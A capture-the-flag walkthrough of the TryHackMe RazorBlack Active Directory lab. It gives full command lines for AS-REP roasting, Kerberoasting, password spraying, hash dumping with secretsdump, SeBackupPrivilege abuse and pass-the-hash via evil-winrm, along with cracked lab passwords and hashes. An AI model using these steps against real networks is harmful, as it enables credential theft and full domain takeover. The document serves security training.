# RazorBlack TryHackMe Walkthrough

## Attack Flow
`Here is the attack chain broken down into simple, step-by-step actions:`

Enumeration found NFS open, so the share was listed and mounted, giving access to an employee .xlsx file. That file's naming pattern was used to build a user.txt list. That list was brute-forced for AS-REP roastable accounts, and the resulting hash was cracked to get a password. That password was sprayed across the user list again, showing sbradley's as expired, so it was reset. With sbradley's new credentials, their NFS/SMB share was listed, revealing a .zip, which was cracked open to reveal ntds.dit and system.hive. Those were used to dump domain hashes, which were then brute-forced against the user list again, returning a hash for lvetrova. That access was used to Kerberoast lvetrova, cracking the ticket to get xyan1d3's credentials. Those credentials gave WinRM access via evil-winrm, where sam and system were downloaded, yielding the Administrator hash from the local SAM database — which was then used to gain full Domain Control.


## Overview
RazorBlack is a medium Active Directory room on TryHackMe. It focuses on enumeration, credential hunting, lateral movement, and privilege escalation to fully compromise the domain.

**Skills covered:** AD Enumeration, AS-REP Roasting, Kerberoasting, Credential Dumping, Pass-the-Hash, Windows Privilege Escalation, SeBackupPrivilege Exploitation, Domain Controller Compromise.

---

## 1. Initial Enumeration
A port scan showed typical Domain Controller ports open: 53 (DNS), 80 (HTTP), 88 (Kerberos), 135 (RPC), 139/445 (SMB), 389 (LDAP), 3389 (RDP). The open Kerberos port confirmed this was a Domain Controller.


<img width="585" height="730" alt="Pasted image 20261209150720" src="https://github.com/user-attachments/assets/a14ce9fd-caa7-4c2b-b3cd-346766043bef" />


## 2. Initial Access via NFS
Port 2049 ran NFS, which is like SMB for file sharing and was an easy entry point. First the available shares were listed,
 ```
 showmount -e 10.49.182.165
 ```
**Note**: **`-e`** stands for **exports**. It queries an NFS server.`showmount -e` may return empty or fail on servers configured strictly for NFSv4.

Then a folder was created to mount the share, and the share was mounted using root (mounting requires root privileges).

```
mkdir mnt
mount 10.49.182.165:/users mnt
ls -la mnt
```


<img width="682" height="438" alt="Pasted image 20261209150754" src="https://github.com/user-attachments/assets/e47d98e3-f737-48a8-908f-55673d68895a" />

Two interesting files turned up: `employee_status.xlsx` and `sbradley.txt`. The txt file held the first flag.


<img width="576" height="83" alt="Pasted image 20261209150819" src="https://github.com/user-attachments/assets/68576c73-7df0-42d6-bb40-ccd05473a0f6" />

 and the spreadsheet listed employee names and roles.

<img width="864" height="437" alt="Pasted image 20261209150846" src="https://github.com/user-attachments/assets/9539f511-d5fc-485e-977f-846dd0b77278" />

## 3. Username Pattern Identification
One file was named after "Steven Bradley," which revealed the username format: first initial + last name. Using the names from the spreadsheet, a username list was built.

```
dport
iroyce 
tvidal 
aedwards
cingram 
ncassidy
rzaydan 
lvetrova 
rdelgado 
twilliams 
sbradley 
clin
```

## 4. AS-REP Roasting Attack
With valid usernames in hand, the next step was checking for AS-REP roasting — 
>**this targets accounts that skip Kerberos pre-authentication, letting an attacker pull their encrypted data and crack it offline. The hashes were requested with impacket, then cracked with hashcat.**

```
impacket-GetNPUsers -usersfile users.txt -request -format hashcat -outputfile ASREProastables.txt razorblack.thm/ -dc-ip 10.49.182.165
```


<img width="1100" height="294" alt="Pasted image 20261209150944" src="https://github.com/user-attachments/assets/43cabbc8-3b59-4b0e-8b84-7df6e06511ac" />

```
hashcat -a 0 -m 18200 ASREProastables.txt /usr/share/wordlists/rockyou.txt
```

>Cracking with hashcat

<img width="1100" height="605" alt="Pasted image 20261209151032" src="https://github.com/user-attachments/assets/cc1eeb8a-f8ba-422e-b206-001496349fe6" />

**Result**: **twilliams : roastpotatoes**

## 5. Credential Reuse and Password Reset Abuse
The recovered password was tested against every user to check for reuse.

```
nxc smb 10.49.182.165 -u users.txt -p roastpotatoes --continue-on-success
```
>This command runs **NetExec (`nxc`)** using the **SMB** protocol to spray a single password (`roastpotatoes`) against every username in `users.txt` on target `10.49.182.165`, without stopping after the first valid login.

<img width="1100" height="350" alt="Pasted image 20261209151121" src="https://github.com/user-attachments/assets/64baa7ee-3ae8-41f7-905f-427c65860659" />

User `sbradley` showed as requiring a password change, meaning the password was correct but expired. Since impacket can perform password resets with valid (expired) credentials, the password was reset directly.

```
impacket-changepasswd raz0rblack.thm/sbradley:roastpotatoes@10.49.185.95 -newpass tomato@123
```
>


<img width="983" height="255" alt="Pasted image 20261209151144" src="https://github.com/user-attachments/assets/48fba707-1e68-4627-866d-8f3c3c753012" />

## 6. SMB Enumeration (as sbradley)
With the new password, shares were re-enumerated, revealing a new accessible share called `trash`.

```
nxc smb 10.49.185.95 -u sbradley -p tomato@123 --shares
```


<img width="1100" height="300" alt="Pasted image 20261209151216" src="https://github.com/user-attachments/assets/fb26e6b2-7fc3-47b0-bc09-21737595153d" />

## 7. Looting the Trash Share
Connecting to the share and downloading its contents turned up a flag, a chat log, and a password-protected zip file.

```
smbclient //10.49.182.165/trash -U sbradley
get sbradley.txt
get experiment_gone_wrong.zip
get chat_log_20210222143423.txt
```

***`Trash share file listing`***


<img width="753" height="388" alt="Pasted image 20261209151319" src="https://github.com/user-attachments/assets/97016fb0-7b14-40df-986c-948626ce6b39" />

`~~sbradley.txt flag and chat log contents~~`


<img width="1100" height="387" alt="Pasted image 20261209151512" src="https://github.com/user-attachments/assets/9ec4e44d-e132-4fad-9fbd-506fce23e3c6" />

The chat log mentioned a CVE being exploited, but attempts to reproduce that exploit didn't work, so focus shifted to the zip file instead.

## 8. Cracking the Zip Password
The zip's password hash was extracted and cracked offline.

```
zip2john experiment_gone_wrong.zip > zip_hash.txt
```

```
john --wordlist=/usr/share/wordlists/rockyou.txt zip_hash.txt
```


<img width="986" height="368" alt="Pasted image 20261209151601" src="https://github.com/user-attachments/assets/a1c855c1-de8e-40a0-8a61-f884ed783402" />

Result: **electromagnetismo**

## 9. Dumping Domain Hashes from the Zip
Inside the zip were `ntds.dit` and `system.hive` — files that hold the entire domain's password hashes. These were extracted and dumped.

```
unzip experiment_gone_wrong.zip
```

```
impacket-secretsdump LOCAL -ntds ntds.dit -system system.hive | tee hash_dump.txt
cat hash_dump.txt | cut -d ":" -f 4 | tee final_hash.txt
```


>**Note**:
> - **`impacket-secretsdump LOCAL`**: Runs Impacket's `secretsdump` locally without connecting to a live target over the network.
  >  
> - **`-ntds ntds.dit -system system.hive`**: Provides the Active Directory database (`ntds.dit`) and registry hive (`system.hive`) needed to decrypt stored secrets.
  >  
> - **`| tee hash_dump.txt`**: Prints the output to your terminal while simultaneously writing it to `hash_dump.txt`.

<img width="955" height="486" alt="Pasted image 20261209151716" src="https://github.com/user-attachments/assets/87baf2e4-8156-4241-996b-0a3e24b53343" />

Extracted all domain user hashes.

The hash list was cleaned up by removing lines at the top and bottom that weren't actual hash entries.
```
cat hash_dump.txt | cut -d ":" -f 4 | tee final_hash.txt
```
>This pipeline reads `hash_dump.txt`, extracts the **4th colon-separated field** from every line, and writes the result to both your terminal and `final_hash.txt`.


<img width="645" height="332" alt="Pasted image 20261209151852" src="https://github.com/user-attachments/assets/2e97a420-b6c3-44b3-b45d-8ba79af7d6bd" />


## 10. Pass-the-Hash Spray
The cleaned hash list was sprayed against all known usernames to find a working hash.

```
nxc smb 10.48.178.141 -u users.txt -H final_hash.txt --continue-on-success
```


<img width="1100" height="285" alt="Pasted image 20261209152119" src="https://github.com/user-attachments/assets/e39f1c08-44e2-4bed-a498-c41054cb075e" />

Result: **lvetrova : f220d3988deb3f516c73f40ee16c431d**

This user had a flag stored inside an encrypted XML credential file in their home directory, which was extracted with PowerShell.

```
$credential = Import-Clixml -Path lvetrova.xml
$credential.GetNetworkCredential().password
```
#### Line-by-Line Breakdown:
>
>- **`$credential = Import-Clixml -Path lvetrova.xml`**: Reads lvetrova.xml file created with `Export-Clixml` and reconstructs the saved PowerShell object (commonly a `PSCredential` containing a username and a `SecureString` password).
  >  
>- **`$credential.GetNetworkCredential().password`**: Converts the `SecureString` inside `$credential` into a `System.Net.NetworkCredential` object and accesses its `.Password` property as plain text.



<img width="834" height="507" alt="Pasted image 20261209152213" src="https://github.com/user-attachments/assets/1d84fb7c-591d-4939-9eb1-1350bb865533" />

## 11. Kerberoasting Attack
Using lvetrova's access, 
>**Service accounts were targeted for Kerberoasting — requesting service tickets that can be cracked offline to recover a service account's plaintext password.**

```
impacket-GetUserSPNs raz0rblack.thm/lvetrova -hashes <hash> -dc-ip 10.49.182.165 -request
```
>An **SPN (Service Principal Name)** links a network service (like a web server or database) to a specific account in Active Directory so users can log into it with Kerberos.
>
>- If an SPN is on a normal **user account**, any logged-in user can ask Kerberos for a service ticket for it.
>
>- That ticket has a piece encrypted with that user's password, so an attacker can save it and try to guess the password offline (**Kerberoasting**).


<img width="1100" height="394" alt="Pasted image 20261209160214" src="https://github.com/user-attachments/assets/988b0b1d-79d1-45dd-8fb2-128638a309e6" />


```
hashcat -a 0 -m 13100 krb_hash.txt /usr/share/wordlists/rockyou.txt
```


<img width="1090" height="175" alt="Pasted image 20261209160259" src="https://github.com/user-attachments/assets/256a5664-5f97-4a0d-baad-904d832df6fe" />

Result: **xyan1d3 : cyanide9amine5628**

## 12. Remote Access via WinRM
These credentials worked for WinRM, giving a full shell.

```
evil-winrm -i 10.49.161.100 -u xyan1d3 -p cyanide9amine5628
whoami /all
```
>**Evil-WinRM** is a Ruby-based command-line tool used in penetration testing to get an interactive PowerShell shell on a Windows machine over **WinRM** (Windows Remote Management).

<img width="727" height="251" alt="Pasted image 20261209160315" src="https://github.com/user-attachments/assets/cd6bd950-114e-4e16-a760-94383b9d231a" />

Checking privileges showed this user had **SeBackupPrivilege** enabled, which is a known privilege escalation path since it allows reading any file regardless of permissions, including protected system files.

## 13. Exploiting SeBackupPrivilege
The privilege was abused to back up and download the SAM and SYSTEM registry hives, which hold local account password hashes.

```
reg save hklm\sam C:\Users\xyan1d3\Documents\sam
reg save hklm\system C:\Users\xyan1d3\Documents\system
download sam
download system
```
>- **`SAM` (Security Account Manager):** Stores local account metadata and password hashes on that host.**`SYSTEM`:** Holds the encryption keys (`Syskey`) used to protect secrets in the `SAM` hive. While - **`ntds.dit`:** The main Active Directory database file containing directory objects, password hashes, and Kerberos secrets.**`SYSTEM`:** Holds the `Syskey` needed to unlock the encrypted secrets inside `ntds.dit`.


<img width="1004" height="313" alt="Pasted image 20261209160338" src="https://github.com/user-attachments/assets/60385782-2a06-480a-9ee2-49887375609b" />

These were dumped locally to recover the local Administrator hash.

```
impacket-secretsdump LOCAL -sam sam -system system
```


<img width="1100" height="336" alt="Pasted image 20261209160635" src="https://github.com/user-attachments/assets/ed203a89-0a7a-4857-8e43-7eff4e10bd44" />

## 14. Full Domain Compromise
The recovered Administrator hash was used directly for a Pass-the-Hash login via WinRM, giving full Domain Controller access.

```
evil-winrm -i 10.49.132.214 -u administrator -H 9689931bed40ca5a2ce1218210177f0c
```


<img width="868" height="275" alt="Pasted image 20261209160717" src="https://github.com/user-attachments/assets/19d43c1c-46db-4777-9bb8-269d555afaba" />

---

## Conclusion
This machine showed how several small misconfigurations chain together into full domain compromise: anonymous NFS access, AS-REP roastable accounts, password reuse, improperly secured domain backups, and excessive user privileges. Together these led to full Domain Administrator access, closely mirroring real-world AD penetration testing engagements.
